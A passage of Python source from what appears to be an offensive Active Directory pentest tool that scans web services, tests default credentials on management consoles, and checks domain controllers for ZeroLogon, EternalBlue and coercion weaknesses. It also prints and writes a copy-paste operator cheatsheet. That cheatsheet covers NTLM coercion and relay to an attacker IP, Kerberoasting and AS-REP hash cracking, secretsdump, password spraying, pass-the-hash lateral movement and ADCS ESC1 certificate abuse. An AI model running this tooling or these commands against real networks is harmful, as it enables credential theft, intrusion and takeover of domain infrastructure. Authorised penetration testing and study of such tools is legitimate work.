        ctx.get_output_path("web", f"{ip}_{port}_tech.txt").write_text(
            "\n".join(techs) + "\nMissing headers: " + ", ".join(missing)
        )


def _webdav_check(ip: str, port: int, proto: str, ctx: "ReconContext") -> None:
    """Check for WebDAV — OPTIONS request, look for PROPFIND in Allow header."""
    base = f"{proto}://{ip}:{port}"
    opts = run_cmd(
        f"curl -sk -X OPTIONS --connect-timeout 5 -D - {base}/ 2>/dev/null | head -15",
        quiet=True, timeout=8, ctx=ctx
    )
    if not opts.strip():
        return
    allow_m = re.search(r"Allow:\s*([^\r\n]+)", opts, re.I)
    if not allow_m:
        return
    allow = allow_m.group(1)
    if re.search(r"PROPFIND|PROPPATCH|MKCOL|COPY|MOVE|LOCK", allow, re.I):
        finding(Severity.HIGH,
                f"WebDAV ENABLED on {base} — Allow: {allow.strip()[:80]}")
        dim(f"  davtest -url {base}/ || cadaver {base}/")
        dim(f"  ntlmrelayx can relay to WebDAV: --no-smb-server -t {base}/")
        ctx.get_output_path("web", f"{ip}_{port}_webdav.txt").write_text(
            f"WebDAV: {base}\nAllow: {allow}\n"
        )
    elif re.search(r"PUT", allow, re.I):
        finding(Severity.MEDIUM, f"HTTP PUT allowed on {base} — check upload capability")


def _default_cred_check(ip: str, port: int, proto: str, base: str,
                         ctx: "ReconContext") -> None:
    """Test default credentials on known management interfaces found during web scan."""
    hdr_file = ctx.output_dir / "web" / f"{ip}_{port}_headers.txt"
    headers  = hdr_file.read_text(errors="ignore") if hdr_file.exists() else ""

    # Determine what's running from headers + port
    service: Optional[str] = None
    mgmt_path: Optional[str] = None

    if re.search(r"Apache-Coyote|Tomcat|Catalina", headers, re.I) or port == 8080:
        service   = "tomcat"
        mgmt_path = "/manager/html"
    elif re.search(r"X-Jenkins|Jenkins", headers, re.I) or port == 8080:
        service   = "jenkins"
        mgmt_path = "/login"
    elif re.search(r"X-Splunkd|Splunk", headers, re.I) or port in (8000, 8089):
        service   = "splunk"
        mgmt_path = "/en-US/account/login"
    elif re.search(r"JBoss|WildFly", headers, re.I):
        service   = "jboss"
        mgmt_path = "/management"
    elif re.search(r"WebLogic", headers, re.I):
        service   = "weblogic"
        mgmt_path = "/console"

    if not service or not mgmt_path:
        return

    creds_to_try = _DEFAULT_CREDS.get(service, [])
    if not creds_to_try:
        return

    info(f"Testing default creds on {Colors.W}{service}{Colors.NC} at {base}{mgmt_path}")

    for user, pwd in creds_to_try[:4]:
        r = run_cmd(
            f"curl -sk -o /dev/null -w '%{{http_code}}' --connect-timeout 5 "
            f"-u '{user}:{pwd}' {base}{mgmt_path} 2>/dev/null",
            quiet=True, timeout=8, ctx=ctx
        )
        code = r.strip()
        if code in ["200", "302"]:
            # Verify it's not just the login page returning 200
            body = run_cmd(
                f"curl -sk --connect-timeout 5 -u '{user}:{pwd}' {base}{mgmt_path} 2>/dev/null | head -c 2000",
                quiet=True, timeout=8, ctx=ctx
            )
            # Check for indicators of successful auth (not login form)
            auth_ok = (
                re.search(r"logout|sign.?out|dashboard|manager.application|welcome.*admin", body, re.I)
                and not re.search(r"invalid.*password|incorrect|failed", body, re.I)
            )
            if auth_ok:
                finding(Severity.CRITICAL,
                        f"DEFAULT CREDS WORK: {service} on {ip}:{port} — {user}:{pwd}")
                dim(f"  Access: {base}{mgmt_path} → user={user} pass={pwd}")
                ctx.get_output_path("web", f"{ip}_{port}_{service}_defaultcreds.txt").write_text(
                    f"URL: {base}{mgmt_path}\nUser: {user}\nPass: {pwd}\n"
                )
                break  # found working creds — stop testing
        elif code == "401":
            dim(f"    {service} 401 with {user}:{pwd}")


def web_discovery(ctx: ReconContext) -> None:
    """Discover web services on hosts."""
    section("STEP 8b — Web Service Discovery")

    web_hits: Dict[str, Any] = {}

    for ip, host in ctx.network_map.hosts.items():
        web_ports_open = [p for p in WEB_PORTS if p in host.ports]
        if not web_ports_open:
            continue

        subsection(f"Web — {host.hostname} ({ip})")

        for port in web_ports_open:
            proto = "https" if port in [443, 8443, 4443, 7443, 9443] else "http"
            base = f"{proto}://{ip}:{port}"

            root = run_cmd(
                f"curl -sko /dev/null -w '%{{http_code}} %{{url_effective}}' --connect-timeout 5 {base}/ 2>/dev/null",
                quiet=True,
                timeout=10,
                ctx=ctx
            )
            if not root.strip() or root.strip().startswith("000"):
                continue

            info(f"Web port {port}: {root.strip()[:80]}")

            # Root-level rejection: 405/403 means the server won't serve
            # path-based requests at all. Skip path scan entirely and explain why.
            root_code = root.strip().split()[0] if root.strip() else "000"
            if root_code in ["405", "403"]:
                dim(f"  {base} — root returns {root_code}, skipping path scan (server rejects method/access)")
                continue

            run_cmd(
                f"curl -sko /dev/null -D - --connect-timeout 5 -L {base}/ 2>/dev/null | head -20",
                quiet=True,
                timeout=10,
                save_to=ctx.get_output_path("web", f"{ip}_{port}_headers.txt"),
                ctx=ctx
            )

            # Fetch root content-length once for catch-all detection.
            # Only enable size-based filter when root > 1000B — avoids
            # false-positiving small pages like IIS default (~703B).
            # When root fetch times out (root_len == -1), fall back to
            # comparing consecutive path sizes.
            root_len = _get_content_length(f"{base}/")
            use_root_filter = root_len > 1000
            catchall_size: Optional[int] = None

            port_hits: List[Dict[str, str]] = []

            for path, desc in WEB_PATHS_AD:
                url = f"{base}{path}"
                r = run_cmd(
                    f"curl -sko /dev/null -w '%{{http_code}}' --connect-timeout 3 -L {url} 2>/dev/null",
                    quiet=True,
                    timeout=8,
                    ctx=ctx
                )
                code = r.strip()
                if not code or code in ["000", "400", "404", "405", "502", "503"]:
                    continue

                # Catch-all detection for 200 responses
                if code == "200":
                    if use_root_filter:
                        path_len = _get_content_length(url)
                        if path_len == root_len or path_len == 0:
                            dim(f"    [skip] {url} — same size as root ({root_len}B), likely catch-all")
                            continue
                    elif root_len == -1:
                        path_len = _get_content_length(url)
                        if path_len > 1000:
                            if catchall_size is None:
                                catchall_size = path_len
                            elif path_len == catchall_size:
                                dim(f"    [skip] {url} — matches prior path size ({path_len}B), likely catch-all")
                                continue

                port_hits.append({"url": url, "code": code, "desc": desc})
                color = Colors.G if code == "200" else Colors.Y if code in ["301", "302", "401", "403"] else Colors.DIM
                print(f"    {color}[{code}]{Colors.NC} {url}  {Colors.DIM}({desc}){Colors.NC}")
                if code in ["200", "401"]:
                    finding(Severity.HIGH if "OWA" in desc or "ADFS" in desc else Severity.MEDIUM, f"{desc} at {url}")

            if port_hits:
                web_hits[f"{ip}:{port}"] = port_hits

            # ── Tech fingerprinting from response headers ──────────────────
            _web_tech_fingerprint(ip, port, proto, ctx)

            # ── WebDAV detection ───────────────────────────────────────────
            _webdav_check(ip, port, proto, ctx)

            # ── Default credential test on discovered services ─────────────
            _default_cred_check(ip, port, proto, base, ctx)

    if web_hits:
        ctx.get_output_path("web", "web_hits.json").write_text(json.dumps(web_hits, indent=2))
        ctx.network_map.web_hits = web_hits
    else:
        dim("No interesting web services found")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 9 — ADCS
# ═══════════════════════════════════════════════════════════════════════════

def adcs_enum(ctx: ReconContext) -> None:
    """Enumerate AD Certificate Services."""
    section("STEP 9 — AD Certificate Services (ADCS)")

    dc_ip = ctx.network_map.dc_ip
    domain = ctx.network_map.domain

    if not dc_ip or not domain:
        warn("Need DC + domain — skipping ADCS")
        return

    info("Detecting certipy installation...")

    cert_info: Tuple[Any, ...] = (None,)
    for path in ["certipy", "certipy-ad", os.path.expanduser("~/.local/bin/certipy")]:
        result = subprocess.run(
            f"{safe_cmd_arg(path)} --help",
            shell=True,
            capture_output=True,
            timeout=10
        )
        if result.returncode in [0, 2]:
            cert_info = ("direct", path)
            break

    if cert_info[0] is None:
        warn("certipy not found")
        warn("Install: pip install certipy-ad --break-system-packages")
        return

    info(f"certipy found via: {cert_info[0]}")

    certipy_out = run_cmd(
        f"{cert_info[1]} find -anonymous -dc-ip {safe_cmd_arg(dc_ip)} -stdout 2>&1",
        save_to=ctx.get_output_path("adcs", "certipy.txt"),
        timeout=60,
        ctx=ctx
    )

    if "unrecognized arguments" in certipy_out:
        warn("certipy unauthenticated enum not supported — needs valid domain credentials")
        warn(f"Once creds obtained: certipy find -u USER@{domain} -p PASS -dc-ip {dc_ip} -stdout")
    else:
        for esc in ["ESC1", "ESC2", "ESC3", "ESC4", "ESC6", "ESC8", "ESC9", "ESC10"]:
            if esc in certipy_out:
                finding(Severity.CRITICAL, f"ADCS {esc} — Certificate privilege escalation possible!")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 9b — COERCION SURFACE
# ═══════════════════════════════════════════════════════════════════════════

def coercion_surface(ctx: ReconContext) -> None:
    """Analyze coercion attack surface."""
    section("STEP 9b — Coercion Surface Matrix")

    dc_ip = ctx.network_map.dc_ip
    if not dc_ip:
        warn("No DCs — skipping coercion checks")
        return

    domain = ctx.network_map.domain
    coercion_results: Dict[str, Any] = {}

    subsection("Print Spooler (MS-RPRN / PrintBug)")
    info("Checking if Print Spooler is running on DC...")
    spooler_check = run_cmd(
        f'rpcclient -U "" -N {safe_cmd_arg(dc_ip)} -c "enumdrivers 3" 2>&1 | head -5',
        timeout=15,
        ctx=ctx
    )
    spooler_running = "driver" in spooler_check.lower() or "info3" in spooler_check.lower()
    coercion_results["PrintSpooler"] = {
        "available": spooler_running,
        "target": dc_ip,
        "exploit": f"python3 printerbug.py {domain}/{{USER}}:{{PASS}} @{dc_ip} {ctx.attacker_ip}",
    }
    if spooler_running:
        finding(Severity.HIGH, f"Print Spooler running on {dc_ip} — PrintBug / SpoolSample possible")
    else:
        dim("Print Spooler status INCONCLUSIVE (NT_STATUS_ACCESS_DENIED via null session)")
        dim(f"  Re-check with creds: rpcclient -U 'USER%PASS' {dc_ip} -c 'enumdrivers 3'")

    subsection("PetitPotam (MS-EFSRPC)")
    venv_py = ctx.network_map.impacket_venv_path
    rpcdump_script = "/usr/share/doc/python3-impacket/examples/rpcdump.py"
    efs_status = None

    if venv_py and Path(rpcdump_script).exists():
        efs_out = run_cmd(
            f"{safe_cmd_arg(venv_py + '/bin/python3')} {safe_cmd_arg(rpcdump_script)} "
            f"@{safe_cmd_arg(dc_ip)} 2>/dev/null | grep -i 'efs\\|c681d488' | head -5",
            timeout=20, ctx=ctx
        )
        efs_status = "efs" in efs_out.lower() or "c681d488" in efs_out.lower()
    elif tool_exists("impacket-rpcdump"):
        efs_out = run_cmd(
            f"impacket-rpcdump @{safe_cmd_arg(dc_ip)} 2>/dev/null | grep -i 'efs\\|c681d488' | head -5",
            timeout=20, ctx=ctx
        )
        efs_status = "efs" in efs_out.lower() or "c681d488" in efs_out.lower()
    else:
        dim("impacket-rpcdump not found — cannot confirm EFS endpoint")

    coercion_results["PetitPotam"] = {
        "available": efs_status,
        "target": dc_ip,
        "exploit": f"python3 PetitPotam.py -d {domain} {ctx.attacker_ip} {dc_ip}",
    }
    if efs_status:
        finding(Severity.HIGH, f"EFS RPC confirmed on {dc_ip} — PetitPotam likely possible")
    elif efs_status is None:
        dim("EFS endpoint status INCONCLUSIVE — rpcdump not available or blocked")
        dim(f"  Re-check with creds: impacket-rpcdump @{dc_ip} | grep -i efs")

    subsection("Coercion Attack Setup")
    print(f"""
  {Colors.Y}NTLM Coercion Attack Chain:{Colors.NC}
  {Colors.DIM}(Coercion checks above are inconclusive via null session — re-verify with creds){Colors.NC}

  {Colors.DIM}# Step 1 — Start Responder (poison LLMNR/NBT-NS)
  sudo responder -I {ctx.interface} -rdwv --disable-ess

  # Step 2 — Start relay BEFORE triggering coercion
  sudo impacket-ntlmrelayx \\
    -tf {ctx.output_dir}/smb/relay_targets.txt \\
    -smb2support --no-http-server

  # Step 3 — Trigger coercion (try all, one may work)
  python3 PetitPotam.py -d {domain} {ctx.attacker_ip} {dc_ip}
  python3 dfscoerce.py -d {domain} -u '' -p '' {ctx.attacker_ip} {dc_ip}
  python3 printerbug.py '{domain}/':''@{dc_ip} {ctx.attacker_ip}

  # Step 4 — With creds re-verify coercion surface:
  rpcclient -U 'USER%PASS' {dc_ip} -c 'enumdrivers 3'   # spooler
  impacket-rpcdump @{dc_ip} | grep -i efs               # petitpotam
  {Colors.NC}""")

    ctx.get_output_path("coercion", "coercion_matrix.json").write_text(json.dumps(coercion_results, indent=2))
    ctx.network_map.coercion = coercion_results
    sys.stdout.flush()  # prevent buffered output bleeding into next section


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 10 — VULNERABILITY CHECKS
# ═══════════════════════════════════════════════════════════════════════════

def vuln_checks(ctx: ReconContext) -> None:
    """Check for known vulnerabilities."""
    section("STEP 10 — Targeted Vulnerability Checks")

    dc_ip = ctx.network_map.dc_ip
    vuln_report: Dict[str, Any] = {}

    if dc_ip:
        subsection("ZeroLogon (CVE-2020-1472)")
        info("Testing for ZeroLogon — unauthenticated DC account takeover...")

        dc_name = ctx.network_map.hosts[dc_ip].hostname if dc_ip in ctx.network_map.hosts else "DC"

        ZL_TESTER = os.path.expanduser("~/Pentest/CVE-2020-1472/zerologon_tester.py")
        zl_out = ""
        zl_method = ""

        if Path(ZL_TESTER).exists():
            info(f"Using zerologon_tester.py against {dc_name} ({dc_ip})...")
            zl_out = run_cmd(
                f"python3 {safe_cmd_arg(ZL_TESTER)} {safe_cmd_arg(dc_name)} {safe_cmd_arg(dc_ip)} 2>&1",
                quiet=True,
                save_to=ctx.get_output_path("vulns", "zerologon_tester.txt"),
                timeout=60,
                ctx=ctx
            )
            zl_method = "zerologon_tester.py"
        else:
            warn(f"zerologon_tester.py not found at {ZL_TESTER} — falling back to nxc")
            zl_out = run_cmd(
                f"nxc smb {safe_cmd_arg(dc_ip)} -M zerologon 2>&1",
                quiet=True,
                save_to=ctx.get_output_path("vulns", "zerologon_nxc.txt"),
                timeout=60,
                ctx=ctx
            )
            zl_method = "nxc"

        if zl_method == "zerologon_tester.py":
            zl_vuln = "attack success" in zl_out.lower()
        else:
            zl_vuln = "VULNERABLE" in zl_out.upper() and "traceback" not in zl_out.lower()

        vuln_report["ZeroLogon"] = {"vuln": zl_vuln, "target": dc_ip, "method": zl_method}

        if zl_vuln:
            finding(Severity.CRITICAL, f"ZeroLogon VULNERABLE on {dc_ip} ({dc_name}) — unauthenticated DC takeover!")
            finding(Severity.CRITICAL, f"Exploit: python3 {ZL_TESTER} {dc_name} {dc_ip}")
        elif not zl_out.strip() or is_network_timeout(zl_out):
            warn(f"ZeroLogon — INCONCLUSIVE (timeout) — re-run manually:")
            dim(f"  python3 {ZL_TESTER} {dc_name} {dc_ip}")
            vuln_report["ZeroLogon"]["vuln"] = None
        else:
            dim(f"ZeroLogon — not vulnerable (checked via {zl_method})")

    subsection("EternalBlue (MS17-010)")
    eb_targets = ctx.network_map.workstations + ctx.network_map.servers + ctx.network_map.dcs
    if eb_targets:
        eb_out = run_cmd(
            f"nmap --script smb-vuln-ms17-010 -p 445 {' '.join(safe_cmd_arg(t) for t in eb_targets)} -oN {ctx.output_dir}/vulns/ms17010_nmap.txt 2>&1",
            save_to=ctx.get_output_path("vulns", "ms17010.txt"),
            timeout=120,
            ctx=ctx
        )
        if "VULNERABLE" in eb_out.upper():
            finding(Severity.CRITICAL, "MS17-010 VULNERABLE hosts found — EternalBlue RCE!")
            vuln_report["MS17010"] = {"vuln": True}
        else:
            dim("MS17-010 — not detected")

    ctx.network_map.vulns = vuln_report
    ctx.get_output_path("vulns", "vuln_report.json").write_text(json.dumps(vuln_report, indent=2))

    crit_vulns = [k for k, v in vuln_report.items() if v.get("vuln")]
    if crit_vulns:
        print(f"\n  {Colors.R}╔══════════════════════════════════════╗{Colors.NC}")
        print(f"  {Colors.R}║  CRITICAL VULNERABILITIES FOUND      ║{Colors.NC}")
        for cv in crit_vulns:
            print(f"  {Colors.R}║  → {cv:<34}║{Colors.NC}")
        print(f"  {Colors.R}╚══════════════════════════════════════╝{Colors.NC}")


# ═══════════════════════════════════════════════════════════════════════════
#  IPv6 DISCOVERY
# ═══════════════════════════════════════════════════════════════════════════

def ipv6_discovery(ctx: ReconContext) -> None:
    """Step 2b — IPv6 multicast sweep and NDP MAC→IPv4 correlation.
    Does NOT check whether the DC has IPv6 — roles not yet known at step 2b.
    That check runs in correlate_ipv6_dc() at step 4b.
    """
    section("STEP 2b — IPv6 Discovery (mitm6 Surface)")

    ipv6_hosts: List[str] = []

    info("Sending IPv6 multicast ping (all-nodes)...")
    mc = run_cmd(
        f"ping6 -c 3 -I {safe_cmd_arg(ctx.interface)} ff02::1 2>/dev/null",
        quiet=True,
        timeout=10,
        ctx=ctx
    )
    for line in mc.split("\n"):
        m = re.search(r"from (fe80::[0-9a-f:]+)", line)
        if m:
            ipv6_hosts.append(m.group(1))

    ipv6_hosts = list(set(ipv6_hosts))

    ipv6_to_ipv4: Dict[str, str] = {}
    if ipv6_hosts:
        ndp_out = run_cmd("ip neigh show", quiet=True, timeout=5, ctx=ctx)
        time.sleep(1)
        ndp_out2 = run_cmd("ip neigh show", quiet=True, timeout=5, ctx=ctx)
        ndp_combined = ndp_out + ndp_out2

        for line in ndp_combined.split("\n"):
            ipv4_m = re.match(r"(\d+\.\d+\.\d+\.\d+)\s+dev\s+\S+\s+lladdr\s+([0-9a-f:]{17})", line, re.I)
            if not ipv4_m:
                continue
            ipv4, mac = ipv4_m.group(1), ipv4_m.group(2).lower()

            parts = mac.split(":")
            if len(parts) == 6:
                parts[0] = format(int(parts[0], 16) ^ 0x02, "02x")
                eui64 = f"fe80::{parts[0]}{parts[1]}:{parts[2]}ff:fe{parts[3]}:{parts[4]}{parts[5]}"
                for v6 in ipv6_hosts:
                    v6_compact = v6.replace("fe80::", "").lower()
                    eui_compact = eui64.replace("fe80::", "").lower()
                    if v6_compact[:8] == eui_compact[:8]:
                        ipv6_to_ipv4[v6] = ipv4
                        break

    mitm6_conditions = {
        "ipv6_hosts_found": len(ipv6_hosts) > 0,
        "hosts": ipv6_hosts,
        "ipv6_to_ipv4": ipv6_to_ipv4,
        "domain": ctx.network_map.domain,
        "dc_ip": None,  # filled by correlate_ipv6_dc() after roles are known
    }

    if ipv6_hosts:
        info(f"IPv6 hosts detected ({len(ipv6_hosts)}):")
        for h in ipv6_hosts:
            ipv4_hint = f"  {Colors.DIM}→ {ipv6_to_ipv4[h]}{Colors.NC}" if h in ipv6_to_ipv4 else ""
            print(f"    {Colors.C}→{Colors.NC} {h}{ipv4_hint}")
        finding(Severity.HIGH, "IPv6 active — mitm6 DHCPv6 poisoning possible")
        dim("  DC IPv6 correlation will run at step 4b after role detection")
    else:
        dim("No IPv6 hosts detected via multicast — may still be worth trying mitm6 blindly")

    ctx.get_output_path("ipv6", "mitm6_conditions.json").write_text(json.dumps(mitm6_conditions, indent=2))
    ctx.network_map.mitm6_conditions = mitm6_conditions


def correlate_ipv6_dc(ctx: ReconContext) -> None:
    """Step 4b — check whether the DC has IPv6. Runs after identify_roles()."""
    mc = ctx.network_map.mitm6_conditions
    if not mc or not mc.get("ipv6_hosts_found"):
        return
    dc_ip = ctx.network_map.dc_ip
    mc["dc_ip"] = dc_ip
    if dc_ip and dc_ip in mc.get("ipv6_to_ipv4", {}).values():
        finding(Severity.CRITICAL,
                f"DC ({dc_ip}) has IPv6 — mitm6 → LDAP relay to DC is HIGH priority attack path")
        info("mitm6 + ntlmrelayx to ldaps://DC = computer account creation + RBCD = DA")
    else:
        dim("DC not found in IPv6 NDP table — mitm6 still worth trying for non-DC relay")
    ctx.get_output_path("ipv6", "mitm6_conditions.json").write_text(json.dumps(mc, indent=2))
    ctx.network_map.mitm6_conditions = mc


# ═══════════════════════════════════════════════════════════════════════════
#  NETWORK MAP DISPLAY
# ═══════════════════════════════════════════════════════════════════════════

def print_network_map(ctx: ReconContext) -> None:
    """Print discovered network map."""
    section("DISCOVERED NETWORK MAP")

    print(f"\n  {Colors.W}Domain:{Colors.NC} {Colors.C}{ctx.network_map.domain}{Colors.NC}\n")

    groups = [
        (ctx.network_map.dcs, "Domain Controllers", Colors.R),
        (ctx.network_map.servers, "Servers", Colors.M),
        (ctx.network_map.workstations, "Workstations", Colors.B),
        (ctx.network_map.linux, "Linux Hosts", Colors.G),
        (ctx.network_map.unknown, "Unknown", Colors.DIM),
    ]

    for ip_list, label, color in groups:
        if not ip_list:
            continue
        print(f"  {color}{label}:{Colors.NC}")
        for ip in ip_list:
            h = ctx.network_map.hosts.get(ip)
            if not h:
                continue
            sign = f"  {Colors.R}[NO SIGNING]{Colors.NC}" if h.signing is False else ""
            print(f"    {color}[{h.role.value:<8}]{Colors.NC} {Colors.W}{h.hostname:<20}{Colors.NC} {ip:<16}{sign}")
            if h.os and h.os != "Unknown":
                print(f"              {Colors.DIM}OS: {h.os}{Colors.NC}")
            print(f"              {Colors.DIM}Ports: {','.join(map(str, sorted(h.ports)[:8]))}{Colors.NC}")
        print()

    map_txt = f"Network Map — {ctx.network_map.domain}\n{'=' * 60}\n"
    for ip, h in ctx.network_map.hosts.items():
        map_txt += f"[{h.role.value}] {h.hostname:<20} {ip}\n"
        map_txt += f"  OS    : {h.os}\n"
        map_txt += f"  Domain: {h.domain}\n"
        map_txt += f"  Ports : {h.ports}\n\n"
    ctx.get_output_path("NETWORK_MAP.txt").write_text(map_txt)


# ═══════════════════════════════════════════════════════════════════════════
#  OPERATOR CHEATSHEET
# ═══════════════════════════════════════════════════════════════════════════

def generate_cheatsheet(ctx: ReconContext) -> str:
    """Generate operator cheatsheet with copy-paste ready commands."""
    dc_ip = ctx.network_map.dc_ip or "DC_IP"
    domain = ctx.network_map.domain or "DOMAIN"
    relay_f = str(ctx.output_dir / "smb" / "relay_targets.txt")
    users_f = str(ctx.output_dir / "kerberos" / "all_valid_users.txt")
    policy = ctx.network_map.password_policy or PasswordPolicy()

    signing_off = [ip for ip, h in ctx.network_map.hosts.items() if h.signing is False]

    cheatsheet = f"""# ════════════════════════════════════════════════════════════════
# OPERATOR CHEATSHEET — {domain}
# Generated : {datetime.now().strftime('%Y-%m-%d %H:%M')}
# Attacker  : {ctx.attacker_ip}  Interface: {ctx.interface}
# Subnet    : {ctx.subnet}
# Output dir: {ctx.output_dir}
# ════════════════════════════════════════════════════════════════

# ── ENVIRONMENT ─────────────────────────────────────────────────
DC        = {dc_ip}
DOMAIN    = {domain}
DOMAIN_DN = {",".join(["DC=" + p for p in domain.split(".")]) if "." in domain else "DC=" + domain}
ATTACKER  = {ctx.attacker_ip}
IFACE     = {ctx.interface}

# ── PHASE 1: INITIAL FOOTHOLD (unauthenticated) ─────────────────

# NTLM Relay — run BOTH simultaneously, then trigger coercion
sudo responder -I {ctx.interface} -rdwv --disable-ess
sudo impacket-ntlmrelayx -tf {relay_f} -smb2support --no-http-server

# Coercion — trigger DC auth (run AFTER relay is ready)
python3 PetitPotam.py -d {domain} {ctx.attacker_ip} {dc_ip}
# OR
python3 dfscoerce.py -d {domain} -u 'guest' -p '' {ctx.attacker_ip} {dc_ip}
# OR (if Spooler running)
python3 printerbug.py '{domain}/guest':''@{dc_ip} {ctx.attacker_ip}

# ── PHASE 2: POST-CRED ENUMERATION ─────────────────────────────
# (replace USER and PASS after getting first credential)

# BloodHound collection
bloodhound-python -u 'USER' -p 'PASS' -d {domain} -dc {dc_ip} -c all --zip -o {ctx.output_dir}/bloodhound/

# LDAP full dump
ldapsearch -x -H ldap://{dc_ip} -D 'USER@{domain}' -w 'PASS' \\
  -b '{",".join(["DC=" + p for p in domain.split(".")]) if "." in domain else "DC=" + domain}' \\
  '(objectClass=*)' > {ctx.output_dir}/ldap/full_dump.txt

# Kerberoasting
impacket-GetUserSPNs {domain}/'USER':'PASS' -dc-ip {dc_ip} \\
  -request -outputfile {ctx.output_dir}/kerberos/spn_hashes.txt
hashcat -m 13100 {ctx.output_dir}/kerberos/spn_hashes.txt /usr/share/wordlists/rockyou.txt

# AS-REP roasting
impacket-GetNPUsers {domain}/ -dc-ip {dc_ip} -no-pass \\
  -usersfile {users_f} -request -outputfile {ctx.output_dir}/kerberos/asrep_hashes.txt
hashcat -m 18200 {ctx.output_dir}/kerberos/asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Secretsdump (if admin on machine)
impacket-secretsdump {domain}/'USER':'PASS'@TARGET_IP

# ── PHASE 3: PASSWORD SPRAY ──────────────────────────────────────
# ⚠ LOCKOUT POLICY:
#   Threshold  : {policy.lockout_threshold or "UNKNOWN — DO NOT SPRAY"}
#   Obs Window : {policy.observation_window or "UNKNOWN"}
#   SAFE LIMIT : {policy.safe_spray_count} sprays per user per window

# Spray — ONLY if lockout threshold confirmed safe
nxc smb {dc_ip} \\
  -u {users_f} \\
  -p 'Password123!' \\
  --continue-on-success --no-bruteforce

# ── PHASE 4: LATERAL MOVEMENT ────────────────────────────────────

# WinRM (DC has port 5985 open)
evil-winrm -i {dc_ip} -u 'USER' -p 'PASS'

# Pass-the-Hash (if you have NTLM hash)
evil-winrm -i {dc_ip} -u 'USER' -H 'NTHASH'
impacket-wmiexec {domain}/'USER'@{dc_ip} -hashes ':NTHASH'
impacket-psexec {domain}/'USER'@TARGET_IP -hashes ':NTHASH'

# SMB command execution (if admin)
nxc smb {' '.join(signing_off[:3]) if signing_off else "TARGETS"} \\
  -u 'USER' -p 'PASS' -x 'whoami'

# ── PHASE 5: ADCS ATTACKS ────────────────────────────────────────

# Enumerate ADCS templates
certipy find -u 'USER@{domain}' -p 'PASS' -dc-ip {dc_ip} -stdout
certipy find -u 'USER@{domain}' -p 'PASS' -dc-ip {dc_ip} -vulnerable

# ESC1 — Request cert with alt UPN (if template vulnerable)
certipy req -u 'USER@{domain}' -p 'PASS' -dc-ip {dc_ip} \\
  -template TEMPLATE_NAME -ca CA_NAME \\
  -upn administrator@{domain}

# ── USEFUL FILE LOCATIONS ────────────────────────────────────────
# Valid users    : {users_f}
# Relay targets  : {relay_f}
# BloodHound zip : {ctx.output_dir}/bloodhound/
# Hashes         : {ctx.output_dir}/kerberos/
# Web hits       : {ctx.output_dir}/web/web_hits.json
# Vuln report    : {ctx.output_dir}/vulns/vuln_report.json
# Coercion matrix: {ctx.output_dir}/coercion/coercion_matrix.json
# Network map    : {ctx.output_dir}/NETWORK_MAP.txt
"""

    cs_path = ctx.get_output_path("CHEATSHEET.md")
    cs_path.write_text(cheatsheet)
    return cheatsheet


def write_observe_artifact(ctx: ReconContext) -> None:
    """Write a stable recon contract artifact for later OODA phases."""
    # Keep this recon-only: no exploitation commands or secrets.
    host_rows: List[Dict[str, Any]] = []
    for ip, h in sorted(ctx.network_map.hosts.items(), key=lambda kv: ipaddress.IPv4Address(kv[0])):
        host_rows.append({
            "ip": ip,
            "hostname": h.hostname,
            "role": h.role.value,
            "os": h.os,
            "ports": sorted(h.ports),
            "signing": h.signing,
            "rdns": h.rdns,
        })

    observe: Dict[str, Any] = {
        "meta": {
            "generated_at": datetime.now().isoformat(),
            "tool": "AD-VAPT recon.py",
            "output_dir": str(ctx.output_dir),
            "opsec_profile": ctx.opsec.name,
        },
        "scope": {
            "subnet": ctx.subnet,
            "interface": ctx.interface,
            "attacker_ip": ctx.attacker_ip,
            "attacker_ipv6": ctx.attacker_ipv6,
        },
        "capabilities": ctx.capabilities,
        "identity": {
            "domain": ctx.network_map.domain,
            "dcs": ctx.network_map.dcs,
            "verified_kdc_ip": ctx.network_map.verified_kdc_ip,
            "kdc_hostnames": ctx.network_map.kdc_hostnames,
            "kdc_ips": ctx.network_map.kdc_ips,
            "identity_conflicts": ctx.network_map.identity_conflicts,
        },
        "inventory": {
            "counts": {
                "total_hosts": ctx.network_map.total_hosts,
                "dcs": len(ctx.network_map.dcs),
                "servers": len(ctx.network_map.servers),
                "workstations": len(ctx.network_map.workstations),
                "linux": len(ctx.network_map.linux),
            },
            "hosts": host_rows,
        },
        "artifacts": {
            "network_map_json": str(ctx.output_dir / "network_map.json"),
            "host_ports_json": str(ctx.output_dir / "host_ports.json"),
            "kdc_verification_json": str(ctx.output_dir / "dns" / "kdc_verification.json"),
            "dc_facts_json": str(ctx.output_dir / "dns" / "dc_facts.json"),
            "summary_json": str(ctx.output_dir / "SUMMARY.json"),
            "cheatsheet_md": str(ctx.output_dir / "CHEATSHEET.md"),
        },
    }

    ctx.get_output_path(OBSERVE_FILENAME).write_text(json.dumps(observe, indent=2))


# ═══════════════════════════════════════════════════════════════════════════
#  FINAL SUMMARY
# ═══════════════════════════════════════════════════════════════════════════

def final_summary(ctx: ReconContext) -> None:
    """Print final summary."""
    section("RECON COMPLETE — OODA ORIENT HANDOFF")

    domain = ctx.network_map.domain or "?"
    dc_names = [ctx.network_map.hosts[ip].hostname for ip in ctx.network_map.dcs if ip in ctx.network_map.hosts]

    print(f"""
  {Colors.W}┌────────────────────────────────────────────────────┐{Colors.NC}
  {Colors.W}│  ENVIRONMENT SUMMARY                               │{Colors.NC}
  {Colors.W}├────────────────────────────────────────────────────┤{Colors.NC}
  {Colors.W}│{Colors.NC}  Subnet        : {Colors.C}{ctx.subnet:<33}{Colors.W}│{Colors.NC}
  {Colors.W}│{Colors.NC}  Domain (FQDN) : {Colors.C}{domain:<33}{Colors.W}│{Colors.NC}
  {Colors.W}│{Colors.NC}  DC(s)         : {Colors.R}{', '.join(dc_names) or 'None':<33}{Colors.W}│{Colors.NC}
  {Colors.W}│{Colors.NC}  Servers       : {Colors.M}{len(ctx.network_map.servers):<33}{Colors.W}│{Colors.NC}
  {Colors.W}│{Colors.NC}  Workstations  : {Colors.B}{len(ctx.network_map.workstations):<33}{Colors.W}│{Colors.NC}
  {Colors.W}│{Colors.NC}  Linux Hosts   : {Colors.G}{len(ctx.network_map.linux):<33}{Colors.W}│{Colors.NC}
  {Colors.W}│{Colors.NC}  Total Hosts   : {Colors.G}{ctx.network_map.total_hosts:<33}{Colors.W}│{Colors.NC}
  {Colors.W}└────────────────────────────────────────────────────┘{Colors.NC}
""")

